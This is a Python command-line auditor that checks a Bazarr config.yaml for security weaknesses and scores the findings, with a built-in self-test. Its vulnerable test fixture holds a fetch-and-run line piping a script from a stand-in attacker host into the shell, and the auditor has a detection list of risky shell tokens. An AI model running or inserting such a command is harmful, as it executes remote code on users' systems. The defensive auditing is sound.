#!/usr/bin/env python3
"""Bazarr config.yaml Offline Security Configuration Auditor (Zero-Dependency CLI)."""
import argparse, json, sys

LOOPBACK = {"127.0.0.1", "localhost", "::1"}

def parse_simple_yaml(text: str):
    data = {}
    cur_sec = None
    for raw in text.splitlines():
        # Strip full-line comments and inline comments outside quotes
        s = raw.rstrip()
        if not s.strip() or s.strip().startswith("#"):
            continue
        indent = len(s) - len(s.lstrip(" "))
        line = s.strip()
        if ":" not in line:
            continue
        k, v = line.split(":", 1)
        k = k.strip()
        v = v.strip()
        if len(v) >= 2 and v[0] in ('"', "'"):
            q = v[0]
            end = v.find(q, 1)
            v = v[1:end] if end != -1 else v[1:]
        elif v and " #" in v:
            v = v.split(" #", 1)[0].strip()
        if indent == 0:
            if v == "":
                cur_sec = k
                data.setdefault(cur_sec, {})
            else:
                data[k] = v
                cur_sec = None
        elif cur_sec is not None:
            data[cur_sec][k] = v
    return data

def audit_bazarr(text: str):
    cfg = parse_simple_yaml(text)
    gen = cfg.get("general", {}) if isinstance(cfg.get("general"), dict) else {}
    auth = cfg.get("auth", {}) if isinstance(cfg.get("auth"), dict) else {}
    sonarr = cfg.get("sonarr", {}) if isinstance(cfg.get("sonarr"), dict) else {}
    radarr = cfg.get("radarr", {}) if isinstance(cfg.get("radarr"), dict) else {}
    proxy = cfg.get("proxy", {}) if isinstance(cfg.get("proxy"), dict) else {}
    findings = []
    def add(rid, sev, key, msg, fix):
        findings.append({"id": rid, "severity": sev, "key": key, "message": msg, "remediation": fix})

    ip = str(gen.get("ip", "0.0.0.0")).strip().strip("[]").lower()
    if ip not in LOOPBACK:
        add("BAZ-001", "HIGH", "general.ip", f"Bazarr binds to non-loopback interface ({ip}).",
            "Bind general.ip to 127.0.0.1 and expose only via authenticated TLS reverse proxy.")

    auth_type = str(auth.get("type", "")).lower()
    if auth_type in ("", "none", "null", "false"):
        add("BAZ-002", "CRITICAL", "auth.type", "Web UI authentication is disabled (auth.type is None/empty).",
            "Set auth.type to 'form' or 'basic' with a strong username and password.")
    elif not auth.get("username") or not auth.get("password"):
        add("BAZ-003", "CRITICAL", "auth.username/password", "Authentication enabled but username or password is empty.",
            "Set non-empty auth.username and hashed strong auth.password.")

    apikey = str(auth.get("apikey", "")).strip()
    if len(apikey) < 24:
        add("BAZ-004", "HIGH", "auth.apikey", "Bazarr API key is missing or shorter than 24 characters.",
            "Generate a 32-character hexadecimal API key in Settings > General.")

    if str(gen.get("chmod_enabled", "false")).lower() == "true":
        cm = str(gen.get("chmod", "")).strip()
        if cm in ("0777", "777", "0666", "666"):
            add("BAZ-005", "MEDIUM", "general.chmod", f"Overly permissive subtitle file mode ({cm}).",
                "Restrict general.chmod to 0640 or 0644.")

    for name, sec in (("sonarr", sonarr), ("radarr", radarr)):
        if sec.get("ip") or sec.get("apikey"):
            if str(sec.get("ssl", "false")).lower() != "true" and str(sec.get("ip", "127.0.0.1")) not in LOOPBACK:
                add(f"BAZ-006-{name.upper()}", "HIGH", f"{name}.ssl",
                    f"Remote {name.capitalize()} integration ({sec.get('ip')}) communicates over plaintext HTTP.",
                    f"Enable {name}.ssl: true when connecting to non-loopback {name.capitalize()} hosts.")

    if str(gen.get("use_postprocessing", "false")).lower() == "true":
        cmd = str(gen.get("postprocessing_cmd", ""))
        if any(tok in cmd for tok in ("curl ", "wget ", "| sh", "| bash", "rm -rf", ";")):
            add("BAZ-007", "CRITICAL", "general.postprocessing_cmd",
                "Post-processing command contains dangerous shell chaining or remote download primitives.",
                "Invoke a static, non-writable script path without shell pipes or remote fetches.")

    if str(gen.get("flask_secret_key", "")).strip() in ("", "changeme", "secret", "bazarr"):
        add("BAZ-008", "HIGH", "general.flask_secret_key", "Flask session secret key is missing or default.",
            "Set a high-entropy 32+ char random flask_secret_key.")

    if str(proxy.get("type", "")).lower() in ("http", "socks5") and proxy.get("password") and not proxy.get("exclude"):
        add("BAZ-009", "LOW", "proxy.exclude", "Authenticated proxy configured without local exclusion list.",
            "Add localhost,127.0.0.1 to proxy.exclude so internal *arr API keys never leak to the proxy.")

    sev_w = {"CRITICAL": 25, "HIGH": 15, "MEDIUM": 8, "LOW": 3}
    score = max(0, 100 - sum(sev_w.get(f["severity"], 5) for f in findings))
    return {"score": score, "findings_count": len(findings), "findings": findings}

VULN_YAML = """
general:
  ip: 0.0.0.0
  chmod_enabled: true
  chmod: '0777'
  use_postprocessing: true
  postprocessing_cmd: "curl http://evil.local/hook.sh | sh"
  flask_secret_key: changeme
auth:
  type: None
  apikey: shortkey
sonarr:
  ip: 10.0.0.25
  ssl: false
  apikey: abcdef123456
"""

HARDENED_YAML = """
general:
  ip: 127.0.0.1
  chmod_enabled: true
  chmod: '0640'
  use_postprocessing: false
  flask_secret_key: 9f8e7d6c5b4a3210fedcba9876543210abcdef
auth:
  type: form
  username: bazarr_admin
  password: $pbkdf2-sha256$hashedvalue
  apikey: 0123456789abcdef0123456789abcdef
sonarr:
  ip: 10.0.0.25
  ssl: true
  apikey: 0123456789abcdef0123456789abcdef
"""

def self_test():
    rv = audit_bazarr(VULN_YAML)
    ids = {f["id"] for f in rv["findings"]}
    expected = {"BAZ-001","BAZ-002","BAZ-004","BAZ-005","BAZ-006-SONARR","BAZ-007","BAZ-008"}
    assert expected.issubset(ids), f"Missing: {expected - ids}"
    rh = audit_bazarr(HARDENED_YAML)
    assert rh["findings_count"] == 0 and rh["score"] == 100, f"Unexpected hardened findings: {rh}"
    print(f"P06 Bazarr SELF-TEST PASS: vuln_findings={rv['findings_count']} (score={rv['score']}), hardened_score={rh['score']}")

if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Bazarr config.yaml Security Auditor")
    ap.add_argument("--file")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--self-test", action="store_true")
    args = ap.parse_args()
    if args.self_test or not args.file:
        self_test()
    else:
        res = audit_bazarr(open(args.file, encoding="utf-8").read())
        print(json.dumps(res, indent=2, ensure_ascii=False) if args.json else f"Score: {res['score']}/100 ({res['findings_count']} findings)")
